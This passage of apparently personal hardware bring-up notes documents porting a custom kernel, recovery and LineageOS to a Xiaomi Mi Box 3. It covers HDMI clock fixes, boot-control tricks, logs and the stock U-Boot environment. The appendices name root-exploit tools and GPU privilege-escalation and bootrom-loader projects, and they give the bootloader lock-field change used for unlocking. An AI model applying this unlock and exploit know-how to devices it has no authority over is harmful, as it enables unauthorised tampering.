character rate parameter was 148352 (correct for 5940 MHz DCO / 40). The pixel clock
arriving at the encoder was 74.25 MHz, half of 148.5 MHz.

### 6.2 Root cause and fix (commit `5f059ad22`)

`drivers/media/vout/hdmitx20/hw/hw_gxl.c` had:

```c
void set_gxl_hpll_clk_out(unsigned int frac_rate, unsigned int clk)
{
    /* TODO */
}
```

The bootloader had left `HHI_HDMI_PLL_CNTL` with `M = 123`, `N = 1` (~2.97 GHz DCO).
GXL has no ×2 pre-multiplier (unlike GXBB). For the 5.94 GHz DCO used by 720p/1080i/
1080p families:

- `M = 0xf7` (247), `N = 1`;
- keep the bootloader's `N`, fractional term and analog loop registers;
- pulse reset bit 28, release, poll lock bit 31 (10 tries × 50 µs);
- log `gxl hpll 5.94G: cntl=0x%x`.

Other `clk` values log `hpll clk %u unhandled, left as-is` for now.

### 6.3 Recovery inherits U-Boot mode

Because U-Boot already set up the display, the kernel logs
`hdmitx20_init_uboot_mode` / `alread display in uboot` and does not call the PLL setup
until a modeset occurs. Forcing one over adb:

```sh
echo "$(cat /sys/class/display/mode)" > /sys/class/display/mode
```

produces:

```text
config HPLL = 5940000 frac_rate = 1
gxl hpll 5.94G: cntl=0xc00002f7
```

and a valid 1080p60 signal. Automating this early in recovery is still a TODO.

### 6.4 Framebuffer mismatch (simplefb vs OSD fb)

- `fb0` is the simplefb created from the U-Boot logo surface at `0x3d800000`; the
  kernel log calls it `simple-framebuffer 3d800000.framebuffer`.
- `fb1` is the real OSD framebuffer registered by `osd_fb` after the media modules
  load; it is the plane actually scanned out to HDMI.

minui opens `/dev/graphics/fb0` (hardcoded), so it was drawing the recovery menu into
the simplefb buffer while the OSD plane was what the TV displayed. Temporary workaround
over adb:

```sh
rm -f /dev/graphics/fb0
ln -s /dev/graphics/fb1 /dev/graphics/fb0
setprop ctl.restart recovery
```

minui then reopened fb0→fb1 and drew the menu visibly. A proper init service with the
right SELinux `seclabel` is still needed; `on init` cannot wait for `fb1` (created later),
and `exec` from init is denied by SELinux.

### 6.5 Other display/input notes

- OSD sysfs attributes `free_scale`, `free_scale_axis`, `window_axis`, `blank` are
  absent from `/sys/class/graphics/fb0` (generic fbdev, modes `U:1280x720p-0`; fb0 is
  720p while the output is 1080p). This is the next display topic after the clock fix.
- Remote is Bluetooth (not IR): the four input devices in recovery (`cec_input`,
  `ir_keypad_common`, `ir_keypad0_0`, `ir_keypad0_1`) receive no events from the Mi
  remote. Stock recovery includes the Broadcom BT stack and bonding data; our recovery
  does not. Interim input: USB keyboard or adb `sendevent`.

---

## 7. Test workflow and safety rules

### 7.1 BCB re-arm rule

Always re-arm the BCB before rebooting during bring-up. It is the only recovery-like
boot hook if a new image fails to boot; forgetting it while both stock and test images
are broken leaves only the maskrom/TPL path. Re-arm from either stock Android or the
custom recovery over adb:

```sh
adb -s 13878580326574 push misc-bcb.bin /tmp/
adb -s 13878580326574 shell 'dd if=/tmp/misc-bcb.bin of=/dev/block/misc bs=1088 count=1'
```

or from the host: `mibox-bcb` (after checking serial/product).

### 7.2 USB stick loop

Current loop still uses the single USB-A port:

1. Boot stock Android or custom recovery, arm BCB over adb.
2. Unplug PC cable, plug FAT32 `ONCE` stick containing `recovery.img` and `dtb.img`.
3. Power-cycle; U-Boot runs BCB → `fatload` → `bootm` subcommands → recovery.
4. Swap back to the adb cable for testing, or keep testing over UART.

### 7.3 Proposed eMMC BCB loop (not yet implemented)

Once recovery works, replace `fatload usb` in the BCB with raw eMMC reads:

```text
mmc dev 0
mmc read 0x1080000 <recovery-start-lba> <count>
mmc read 0x1000000 <dtb-start-lba> <count>
bootm start 1080000; bootm loados; bootm prep; bootm go
```

The bypass is independent of the storage source. If recovery is written to
`mmcblk0p6` and the DTB stored in a spare area or `dtbo`, then the adb cable can stay
connected permanently. This requires careful backup/restore and validation of the
`mmc read` syntax on this 2015.01 U-Boot.

### 7.4 Backups and restore path

- Full stock partition dump:
  `~/once/backups/once-full-20261213-043424/` (20 partitions, bootloader, boot0/1,
  `MANIFEST.txt` with SHA-256, `by-name.txt`, `proc-partitions.txt`).
- Stock recovery image SHA-256: `e2dbea976f6193aa6704b5cfcf7ef6f00494100f85d6745e623df71dcea89fed`.
- Signed full stock OTA: `~/once/30199226c8b29962145c423a8dccd266c3800542.zip`
  (SHA-256 `eb835585e319817b0bbd2846202a3d876bb1eb8878ec8c51e5707bf4fff620f9`);
  applying it from stock recovery restores system, DTB, recovery and bootloader and
  keeps the box recoverable.
- Stock boot partition and DTB were kept; our bring-up DTB has never been written to
  `/dev/dtb` on stock in the final workflow (loaded from USB/BCB).

---

## 8. Build notes and commits

### 8.1 Commits (`common_drivers`, branch `once-bringup`)

```text
5f059ad22  media: hdmitx20: gxl: program HDMI-PLL multiplier for 5.94GHz
2dac5482a  DNM: arm64: configs: once: route kernel console to serial for bringup
704af3b83  media: osd: once: guard reserved-memory fb probe and free
14f41acdb  arm64: dts: amlogic: once: correct eMMC partition table to stock layout
a3fa23884  mmc: amlmmc: once: build partition table from DT /partitions
c059c0ce2  usb: dwc_otg: Defer probe instead of crashing on clk EPROBE_DEFER
f1a302ee2  DNM: arm64: once: Add an early framebuffer console for bringup
186af87ab  arm64: configs: once: Enable brcmfmac for Wi-Fi
```

Other device trees: `device/xiaomi/once` (fork of `beast`, SELinux permissive during
bring-up); build tree `android_kernel_xiaomi_once-build`; vendor blobs
`proprietary_vendor_xiaomi_once`.

### 8.2 Kleaf / Bazel build gotcha

Kleaf/Bazel builds from a generated repo manifest that lists only project paths, not
revisions. When the manifest content stays identical, Bazel reuses a cached kernel
source snapshot and ignores source edits/commits. In one case `rm -rf KERNEL_OBJ`
re-copied the old `dwc_otg.ko`, so the image appeared rebuilt but had the identical
module checksum (`69fea9b3…`). Force invalidation:

```sh
rm -rf out/target/product/once/obj/KERNEL_BAZEL_OUT \
       out/target/product/once/obj/KERNEL_OBJ
m recoveryimage
```

Verify the built artifact's contents (hash/disassembly), not just the build timestamp.
The clean rebuild worked; `mibox-bcb` / `adb` tests then proceeded.

### 8.3 Staging paths

- `~/once/usb-recovery-test/` — `recovery.img`, `dtb.img`, `misc-bcb.bin`,
  `misc-zero.bin`, saved `misc-before-*.bin` backups.
- `~/once/usb-recovery-test/staging-mpt/` — later recovery + DTB builds.
- `~/once/bcb-backups/` — backups written by `mibox-bcb`.
- `~/once/unbrick/work/uart3.log`, `uart4.log` — UART captures from the bring-up days.

---

## 9. Log excerpts

### 9.1 Blank signature rejection (`uart3.log`)

```text
INFO:    BL3-2: CONFIG_DEVICE_SECURE 0xb200000e
aml log : R1024 check pass!
...
aml log : R~1024 check fail with ERR = 1752
[BL31]: tee size: 0
...
```

### 9.2 Missing AMLSECU wrapper (silent hang)

```text
aml log : R1024 check pass!
...
domain-0 init dvfs: 4
```

No kernel messages after the DVFS line; the wrapper check failed before U-Boot image
parsing.

### 9.3 First 5.15 kernel boot + `osd_probe` panic (`uart4.log`)

```text
Linux version 5.15.226-android14-11-g3ea20546d470
Machine model: Xiaomi Mi Box 3
...
Freeing initrd memory: 9232K
...
[    4.566431] Unable to handle kernel read from unreadable memory at virtual address 0000000000000000
[    4.661147] pc : __pi_strcmp+0xb8/0xf0
[    4.665948] lr : osd_probe+0x4a8/0xcb0
...
[    4.764400]  platform_probe+0xa8/0xd0
[    4.768969]  really_probe+0xc4/0x304
...
```

### 9.4 60-second no-map panic (`uart4.log`)

```text
[   64.627789] aml_media: free_reserved_mem 4596 logo start_addr=3d800000, end=3e000000
[   64.634865] Unable to handle kernel paging request at virtual address ffffff803d800000
[   64.776866] Workqueue: events mem_free_work
[   64.790190] pc : __memset+0x16c/0x188
[   64.794923] lr : aml_free_reserved_area+0x78/0x124
...
[   64.895150]  mem_free_work+0xb8/0xf8
```

### 9.5 Fixed boot with DT partition fallback (`uart4.log`)

```text
[    4.094781] ... [mmc]: get_partition_from_dts: built 20 partitions from DTS /partitions
[    4.111300] ... [mmc]: [mmcblk0p01]           bootloader  offset 0x000000000000, size 0x000000400000
[    4.167554] ... [mmc]: [mmcblk0p06]             recovery  offset 0x000011400000, size 0x000001800000
[    4.252368] ... [mmc]: [mmcblk0p12]                 boot  offset 0x000017400000, size 0x000001000000
[    4.391001] ... [mmc]: [mmcblk0p20]                 data  offset 0x000079c00000, size 0x000158400000
[    4.493934] ... [mmc]: Exit aml_emmc_partition_ops OK.
```

### 9.6 No-map free fixed (`uart4.log`)

```text
[   66.673938] aml_media: free_reserved_mem 4597 logo start_addr=3d800000, end=3e000000
[   66.742166] aml_media: free_reserved_mem: fb reserved area 3d800000 is no-map, skip reclaim
```

---

## 10. Open items

- Wire an automatic modeset at recovery boot (or have recovery trigger the HDMI PLL
  for the inherited U-Boot mode) so no manual sysfs write is needed.
- Replace the manual fb0→fb1 symlink/restart with a proper service/init hook.
- Restore OSD scaling attributes (`free_scale`, `free_scale_axis`, `window_axis`,
  `blank`) for menus at 1080p; align fb0 geometry (720p) with vinfo (1080p) cleanly
  rather than hardcoding.
- Port Broadcom Bluetooth stack / remote bonding to recovery so the Mi remote works
  (or keep USB keyboard/adb as interim).
- Implement and validate the eMMC BCB boot loop (`mmc read` from recovery partition).
- Finish LineageOS 24.0 system bring-up and flashing (vendor/odm sizes and partition
  growth beyond stock layout need a deliberate plan and data wipe).

---

## 11. Sources and tools

- First article and exploit dossier:
  `/home/onelots/blog-content/content/posts/rooting-mi-box-3/index.md`,
  `/home/onelots/blog-content/static/files/mibox3-dossier-technique.md`
- Kernel source (Amlogic common drivers, LineageOS 24.0 / 5.15):
  `kernel/platform/kernel-5.15/vendor/amlogic/common_drivers`
  (fork: `github.com/onelots/android_kernel_amlogic_common_drivers`, branch `once-bringup`)
- Drivers studied:
  - `drivers/mmc/host/mmc_dtb.c`, `mmc_dtb.h`
  - `drivers/media/osd/osd_fb.c`
  - `drivers/media/vout/hdmitx20/hw/hw_gxl.c`, `hw_clk.c`
  - `drivers/usb/dwc_otg/310/usbphy.c`, `dwc_otg_driver.c`
  - `arch/arm64/boot/dts/amlogic/gxl_s905x_once.dts`,
    `partition_mbox_once.dtsi`
- U-Boot A9 analysis artifacts:
  `~/once/unbrick/work/secboot-analysis/bl33_decompressed.bin`
- Stock FDT reference:
  `~/once/fdt.dtb` (live stock DTB; `/partitions` node and stock properties)
- Tools: `mibox-bcb`, `mibox-pwn`, `mibox-r`, `mibox-shell`, `mibox-fastboot`,
  `rebootto`, `pp_poke`, `r`.
- Prior art / GPU exploit references:
  - `lr-m/RIPMaliUtgard`: <https://github.com/lr-m/RIPMaliUtgard>
  - `Yeuoly/mitv4-utgard-lpe` (MIT): <https://github.com/Yeuoly/mitv4-utgard-lpe>
  - Amlogic `mali-driver` source commit:
    <https://android.googlesource.com/kernel/amlogic-tv-modules/mali-driver/+/7c6e2c22d0cb0e39e969e39bdc0398a2c2f205d9>
- BootROM / maskrom / image-decryption references:
  - Frederic `amlogic-usbdl`: <https://github.com/frederic/amlogic-usbdl>
    (write-up: <https://fredericb.info/2021/02/amlogic-usbdl-unsigned-code-loader-for-amlogic-bootrom.html>)
  - Raxone S905/S905X/S905W port: <https://github.com/Raxone/amlogic-usbdl_s905_s905x_s905w>
  - `superna9999/pyamlboot`: <https://github.com/superna9999/pyamlboot>
  - `mrnguyen211190/mibox_firmware_unbrick`:
    <https://github.com/mrnguyen211190/mibox_firmware_unbrick>
  - `radxa/aml-flash-tool`: <https://github.com/radxa/aml-flash-tool>
  - `yangfl/s905-decrypt`: <https://github.com/yangfl/s905-decrypt>
  - `tchebb/amlogic-hdmiboot-avr`: <https://github.com/tchebb/amlogic-hdmiboot-avr>
  - `oddsolutions/sabrina-unlock-v2` (env `--unlock-only` reference, Nolen Johnson):
    <https://github.com/oddsolutions/sabrina-unlock-v2>
- Standard references:
  - U-Boot documentation: <https://docs.u-boot.org/>
  - Linux reserved memory / CMA:
    <https://www.kernel.org/doc/html/latest/devicetree/bindings/reserved-memory/reserved-memory.yaml>
  - Linux DMA-API: <https://www.kernel.org/doc/html/latest/core-api/dma-api.html>
  - Android boot image / BCB conventions:
    <https://source.android.com/docs/core/architecture/bootloader>

---

## Appendix E — Stock U-Boot environment (decoded from `env.img`)

The stock 4 MiB `env` partition dump (first 64 KiB copy CRC32 `0x77357a62`, 61 entries)
contains these key variables. Values are copied verbatim from the dump:

```text
lock=10001000
bootdelay=1
loadaddr=1080000
dtb_mem_addr=0x1000000
upgrade_step=2
usb_burning=echo  security mode
bootcmd=run storeboot
```

Exact boot scripts:

```text
preboot=run cmdline_keys;run bcb_cmd; run factory_reset_poweroff_protect;run upgrade_check;run init_display;run storeargs;bcb uboot-command;run switch_bootmode;

recovery_from_udisk=setenv bootargs ${bootargs} aml_dt=${aml_dt} recovery_part={recovery_part} recovery_offset={recovery_offset};if fatload usb 0 ${loadaddr} aml_autoscript; then autoscr ${loadaddr}; fi;if fatload usb 0 ${loadaddr} recovery.img; then if fatload usb 0 ${dtb_mem_addr} dtb.img; then echo udisk dtb.img loaded; fi;wipeisb; bootm ${loadaddr};fi;

recovery_from_flash=get_valid_slot;echo active_slot: ${active_slot};if test ${active_slot} = normal; then setenv bootargs ${bootargs} aml_dt=${aml_dt} recovery_part={recovery_part} recovery_offset={recovery_offset};if itest ${upgrade_step} == 3; then if ext4load mmc 1:2 ${dtb_mem_addr} /recovery/dtb.img; then echo cache dtb.img loaded; fi;if ext4load mmc 1:2 ${loadaddr} /recovery/recovery.img; then echo cache recovery.img loaded; wipeisb; bootm ${loadaddr}; fi;else fi;if imgread kernel ${recovery_part} ${loadaddr} ${recovery_offset}; then wipeisb; bootm ${loadaddr}; fi;else setenv bootargs ${bootargs} aml_dt=${aml_dt} recovery_part=${boot_part} recovery_offset=${recovery_offset};if imgread kernel ${boot_part} ${loadaddr}; then bootm ${loadaddr}; fi;fi;

storeboot=get_system_as_root_mode;echo system_mode: ${system_mode};if test ${system_mode} = 1; then setenv fs_type ro rootwait skip_initramfs;run storeargs;fi;get_valid_slot;get_avb_mode;echo active_slot: ${active_slot} avb2: ${avb2};if test ${active_slot} != normal; then setenv bootargs ${bootargs} androidboot.slot_suffix=${active_slot};fi;if test ${avb2} = 0; then if test ${active_slot} = _a; then setenv bootargs ${bootargs} root=/dev/mmcblk0p23;else if test ${active_slot} = _b; then setenv bootargs ${bootargs} root=/dev/mmcblk0p24;fi;fi;fi;if imgread kernel ${boot_part} ${loadaddr}; then bootm ${loadaddr}; fi;run update;

update=run usb_burning; if usb start 0; then run recovery_from_udisk;fi;run recovery_from_flash;

switch_bootmode=get_rebootmode;if test ${reboot_mode} = factory_reset; then setenv reboot_mode_android normal;run storeargs;run recovery_from_flash;else if test ${reboot_mode} = update; then setenv reboot_mode_android normal;run storeargs;run update;else if test ${reboot_mode} = quiescent; then setenv reboot_mode_android quiescent;run storeargs;setenv bootargs ${bootargs} androidboot.quiescent=1;else if test ${reboot_mode} = recovery_quiescent; then setenv reboot_mode_android quiescent;run storeargs;setenv bootargs ${bootargs} androidboot.quiescent=1;run recovery_from_flash;else if test ${reboot_mode} = cold_boot; then setenv reboot_mode_android normal;run storeargs;else if test ${reboot_mode} = fastboot; then setenv reboot_mode_android normal;run storeargs;fastboot;fi;fi;fi;fi;fi;fi;if monitor_bt_cmdline; then run update; fi;

initargs=init=/init loglevel=1 console=ttyS0,115200 no_console_suspend earlycon=aml_uart,0xc81004c0 ramoops.pstore_en=1 ramoops.record_size=0x8000 ramoops.console_size=0x4000
```

Environment binary layout: each 64 KiB copy starts with little-endian CRC32 over the
following `0xfffc` bytes; the data is a NUL-separated `key=value` list terminated by an
empty entry and zero padding. `lock` is 8 ASCII chars mapped to `LockData_t`:
`major, minor, unlock_ability, reserved1, lock_state, lock_critical_state,
lock_bootloader, reserved2` (`10001000` stock → `10100000` unlock).

## Appendix F — Artifacts, scripts, hashes, and lab paths

### Host tools and scripts

- `~/.local/bin/mibox-bcb` — BCB arm/build/show/clear/restore tool (verified readback,
  backups in `~/once/bcb-backups/`).
- `~/.local/bin/mibox-pwn`, `mibox-r`, `mibox-shell`, `mibox-fastboot`,
  `mibox-install`, `mibox-ensure-installed`, `mibox-serial`.
- `/home/onelots/once/once-env-unlock.sh`, `once-env-restore.sh`,
  `tools/patch_env_unlock.py` — environment unlock/restore.
- `/home/onelots/once/once-dump.sh`, `once-dump-root.sh` — partition dump scripts.
- `/home/onelots/once/once-bcb-recovery-test.sh` — earlier explicit-serial BCB helper
  (superseded by `mibox-bcb`).
- `/home/onelots/once/tools/rebootto` — raw reboot syscall helper (`rebootto fastboot`,
  `rebootto normal`, `rebootto update`, etc.).
- `/home/onelots/mibox3-root/exploit/` — `pp_poke`, `x`, `r`, `rootshell`, `rootme`,
  `setcore`, `insmodder`, `peek2`, `pp_read`, `gpu_cal`, `pp_ex` and sources.
- `~/once/unbrick/work/to_tpl.py`, `flash_a9.py`, `finalize_a9.py`, `sdat2img.py`,
  `restore_stock_full.py`, `MORNING_REPORT.md`, `wipe_bcb.py`.
- `~/once/unbrick/work/secboot-analysis/bl33_decompressed.bin` — decompressed U-Boot A9.
- `~/once/fdt.dtb` — live stock FDT reference (`/partitions` node, stock properties).
- `~/once/unbrick/work/uart3.log` (2.7 MB) and `uart4.log` (~950 KB) — UART captures.
- `~/once/usb-recovery-test/` — `recovery.img`, `dtb.img`, `misc-bcb.bin`,
  `misc-zero.bin`, saved `misc-before-*.bin`, `README.txt`; `staging-mpt/` — later
  recovery + DTB builds.
- `~/once/backups/once-full-20261213-043424/` — full stock dump + `MANIFEST.txt` SHA-256,
  `by-name.txt`, `proc-partitions.txt`, `sys-geometry.txt`, stock DTB reference.
- Build host: `ssh build`, tree `/home/onelots/lineage-24.0`, device `device/xiaomi/once`,
  `common_drivers` fork branch `once-bringup`.

### Known hashes and build artifacts (lab notes; verify files before reuse)

- BCB payload `misc-bcb.bin` (1088 bytes):
  `49d45f8df62804a3d93eed68656bf7b1a9530c37513570872a79f5fc42c1f95e`.
- Stock recovery partition image:
  `e2dbea976f6193aa6704b5cfcf7ef6f00494100f85d6745e623df71dcea89fed` (25,165,824 bytes).
- Stock live FDT `fdt.dtb` (dump /dtb):
  `ac5691ae0465ffa6e4a9912860dc8150f98aa468d9e13ec0ec0e1d48057021ff` (256 KiB dump;
  59,424-byte `dt.img` inside OTA is the encrypted dtb).
- Stock dtbo dump: `f7cd9d4aaa3dec7d8f4e8e4f761f2aa46fb7b77b1c3b46f99675dad12839bf43`.
- Signed full OTA `30199226c8b29962145c423a8dccd266c3800542.zip` (681 MB):
  `eb835585e319817b0bbd2846202a3d876bb1eb8878ec8c51e5707bf4fff620f9`.
- Bring-up `dtb.img` after OSD `compatible` fix: 37,821 bytes,
  `ef66c5a907218666e2f357b6da9323b4dcc9ca8ae8ba3e9b7a79d5d6ca38685d` (old 37,793 bytes
  `5a3d2a63f323f146cc99f7ee02f26c8bc77900c45d5f027fb460c40ec2052c63`).
- Staging `staging-mpt/` at 2026-12-16 04:10 notes: recovery SHA-256
  `5fc1396964bce64ca346cc07c4f94f3bd9e183dee746f3738198013e0116581c` (25,165,824 bytes),
  dtb `d7562f18e992d55f1379afaa201ed0a390eec3d0aa8c3ff5a35a9ff0eb8bdd04`.
- Later 2026-12-16 13:00 notes: flashed recovery `0424aedd…` (working + remap mort),
  dtb `d7562f18…`; included in tree/notes for traceability.
- `dtb.img` from build is identical to `KERNEL_OBJ/gxl_s905x_once.dtb`; normal
  `m recoveryimage` emits it.

## Appendix G — Other bring-up notes outside the boot story

Collected from the same lab notes so later work does not need to re-derive them:

- **Stock DTS deltas (Android 7/9 stock vs beast P212):**
  - sysled on GPIODV_24, active low — missing in inherited DTS;
  - no GPIO keypad in stock — drop beast DPAD_DOWN key on GPIOAO_2;
  - CEC OSD name `MiBox`;
  - LED node; analog audio: DIO2133 amp on GPIOH_5 + internal T9015 DAC for AV jack,
    T9015 vendor codec (`amlogic,aml_codec_T9015`), amp as GPIO hog (commits
    `05a121b14`, `c18e88d45`; untested on HW, vendor T9015 driver does not enable
    CLKID_ACODEC gate itself);
  - Wi-Fi power GPIOX_6, IRQ GPIOX_7 (high), 32k clock GPIOX_16 (PWM_E); BT reset
    GPIOX_17; eMMC reset BOOT_9; USB vbus GPIOAO_3; HDMI EDID i2c-gpio GPIOH_1/H_2;
    audio mute GPIOH_5.
- **Wi-Fi/BT:** Broadcom AP6255 (BCM43455 C0) or AP6256 (BCM43456 C5); stock uses
  bcmdhd (`dhd.ko`, `fw_bcm43455c0_ag*.bin`/`fw_bcm43456c5_ag*.bin`,
  `nvram_ap6255.txt`/`nvram_ap6256.txt`, no clm_blob). brcmfmac can handle both, but
  vendor bcmdhd firmware is not directly usable; 43455 firmware is in linux-firmware,
  43456 is vendor-sourced. Kernel config commits: `186af87ab` (once_defconfig
  BRCMFMAC/BRCMUTIL + WLAN_VENDOR_BROADCOM); `once-build` 6c63f61. Device side still
  needs commercial swap (remove Realtek rtl8822bs, add brcmfmac modules/firmware/nvram,
  WiFi HAL config). BT: `/dev/ttyS1`, BCM4345C0/C5 hcd, Xiaomi remote firmware
  `Vendor_2717_Product_32b9_*.bin`.
- **Remote in recovery:** Mi remote is Bluetooth, not IR; recovery input devices seen
  are cec_input/ir_keypad; stock recovery had Broadcom BT stack/bonding. USB keyboard
  works (not in `ro.minui.blacklist_input_devices`), as does adb `sendevent` after a
  rebuild if needed.
- **Recovery UI mechanics:** minui hardcodes `/dev/graphics/fb0`; remap to fb1 and
  `setprop ctl.restart recovery`. `on init` cannot wait for fb1 (created after osd
  module loads) and `exec` from init is blocked by SELinux; use a service with
  `seclabel`.
- **Build/layout notes:** recovery partition is 24 MiB, stock Android 9 Treble layout;
  full LineageOS vendor/odm/system product sizes from beast do not fit without
  repartition + data wipe. Stock recovery header v1 vs our v2 (`BOARD_INCLUDE_DTB_IN_BOOTIMG`).
  `fastboot boot` no-op on U-Boot 2015.01. `fastboot flash recovery/dtb/dtbo` was also
  observed as no-op in one later test; boot loader / dd / optimus were the working paths.

